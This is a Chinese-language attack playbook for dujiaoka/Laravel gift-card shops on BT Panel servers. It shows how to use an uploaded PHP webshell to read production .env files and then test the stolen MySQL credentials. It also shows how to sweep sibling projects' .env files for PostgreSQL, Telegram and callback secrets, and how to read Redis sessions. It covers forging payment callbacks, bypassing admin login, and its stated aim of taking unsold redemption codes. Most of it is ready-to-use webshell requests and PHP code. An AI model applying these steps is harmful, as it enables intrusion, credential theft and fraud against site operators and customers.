# 上传 PHP 马 → 读生产 .env → 远程 MySQL 直连 + 同机兄弟项目凭据连带泄露

## 0. 背景与适用面
- 目标：发卡/礼品卡站（dujiaoka / Laravel 6 系），跑在宝塔面板的单机上，站点根 `/www/wwwroot/<domain>/`。
- 该机器同时托管多个项目（`/www/wwwroot/<p1>`、`/www/wwwroot/<p2>` …），每个项目一个 `.env`。
- 漏洞链：任意文件上传/上传目录可执行 PHP（或 Ignition debug RCE 直接落地马）→ 一句话马 → 读 `.env` → 拿到远程 MySQL 四元组 / PostgreSQL 连接串 / Telegram Bot Token / 内部 API Token / 回调签名密钥。

## 1. 前置条件
1. 有一个可 POST 执行 PHP 的马。典型路径：`/uploads/tinymce/images/<32hex>.php`，参数名如 `i12496`。
2. PHP 进程对 `/www/wwwroot/**` 有读权限（默认宝塔 www 用户就是站点 owner）。
3. 若 `.env` 里的 DB_HOST 是公网 IP，执行机需能直连该 3306；若是 127.0.0.1，则所有数据库动作都必须在马里做。

## 2. 主请求（读 .env）
```http
POST /uploads/tinymce/images/02470c0010acafccc3e05309712917af6af68858867bc.php HTTP/1.1
Host: <HOST>
Content-Type: application/x-www-form-urlencoded
Content-Length: <n>

i12496=echo file_get_contents('/www/wwwroot/<domain>/.env');
```

返回样例（凭据已脱敏）：
```
APP_NAME=Laravel
APP_ENV=production
APP_KEY=base64:<REDACTED>
APP_DEBUG=false
DB_CONNECTION=mysql
DB_HOST=<REMOTE_DB_IP>
DB_PORT=3306
DB_DATABASE=<DB_NAME>
DB_USERNAME=<DB_USER>
DB_PASSWORD=<REDACTED>
REDIS_HOST=127.0.0.1
REDIS_PASSWORD=
REDIS_PORT=6379
```

判据：正文出现 `APP_KEY=base64:` 与 `DB_*` 系列键 → 成立。
常见失败原因：
- 404/空 → 马被清理或站点根不是该路径；先 `echo implode("\n",scandir('/www/wwwroot'));`。
- 500/空白 → 马被 open_basedir 限制或 `disable_functions` 掐了 `file_get_contents`；改用 `include`/`fopen`/`SplFileObject`。
- 输出被截断 → 用 `file_get_contents` 分片或 `readfile`。

## 3. 凭据验活（PDO 直连远程 MySQL）
```http
i12496=$p=new PDO('mysql:host=<REMOTE_DB_IP>;port=3306;dbname=<DB_NAME>','<DB_USER>','<DB_PASSWORD>');
        echo 'CONNECTED';
        foreach($p->query('show databases') as $r) echo $r[0].PHP_EOL;
```
期望：
```
CONNECTED
information_schema
<DB_NAME>
```
进一步确认表规模与业务面：
```
show tables;  -- 本目标 70 张业务表
```
错误码判读：
- `SQLSTATE[HY000] [1045]` → 口令错/账号无该库权限；
- `SQLSTATE[HY000] [2002]` → 网络不通（安全组/防火墙/DB_HOST 写的是内网名）；
- `SQLSTATE[HY000] [1049]` → 库名不存在。

## 4. 同机兄弟项目 .env 横向
```php
foreach (glob('/www/wwwroot/*/.env') as $f) {
    echo "==== $f ====\n";
    echo file_get_contents($f), "\n";
}
```
本目标第二份 `.env`（`/www/wwwroot/<p2>/.env`）泄露内容（脱敏）：
```
DATABASE_URL=postgresql://<PG_USER>:<REDACTED>@127.0.0.1:5432/<PG_DB>
BOT_TOKEN=<REDACTED>
ADMIN_API_TOKEN=<REDACTED>
*_CALLBACK_SECRET=<REDACTED>
```
利用要点：
- PostgreSQL 只绑 127.0.0.1 → 必须回到 PHP 层用 `pg_connect()` 或先做端口转发。
- Telegram Bot Token → `https://api.telegram.org/bot<TOKEN>/getMe`（再 `getChat`/`getChatAdministrators` 拿运营群）。
- 回调密钥 → 伪造支付/链上回调（签名字段常为 `HMAC-SHA256(body, secret)`，先在源码里确认签名拼接顺序）。
- `ADMIN_API_TOKEN` → 直接打内部管理 API，Bypass 后台登录。

## 5. Redis 无口令（快速旁路）
```php
$r = new Redis(); $r->connect('127.0.0.1', 6379);
print_r($r->keys('*'));
```
Laravel 常把 session 与队列放 Redis：可读管理员 session（改 `laravel_session` Cookie 直接进后台），或读队列里的发卡任务。只读、别 flushdb。

## 6. 判据汇总
| 阶段 | 成立标志 |
|---|---|
| 读 .env | 200 + `APP_KEY=base64:` + `DB_PASSWORD=` |
| 库直连 | `CONNECTED` + `show databases` 返回业务库 |
| 横向 | `glob('/www/wwwroot/*/.env')` 命中 ≥2 份，且含 PG/TG/回调密钥 |
| 价值判定 | 业务库可读（订单/卡密表），或 Token 验活成功 |

## 7. 落地注意
- 全程只读（`file_get_contents` / `show` / `keys`），改配置与写库前先备份。
- 凭据留在内存与 KB，别写到目标可访问目录。
- 本条目只解决"拿到凭据面"，取"未售兑换凭证"还需按业务表结构继续查（订单表 status/未核销标记 + 卡密表 join）。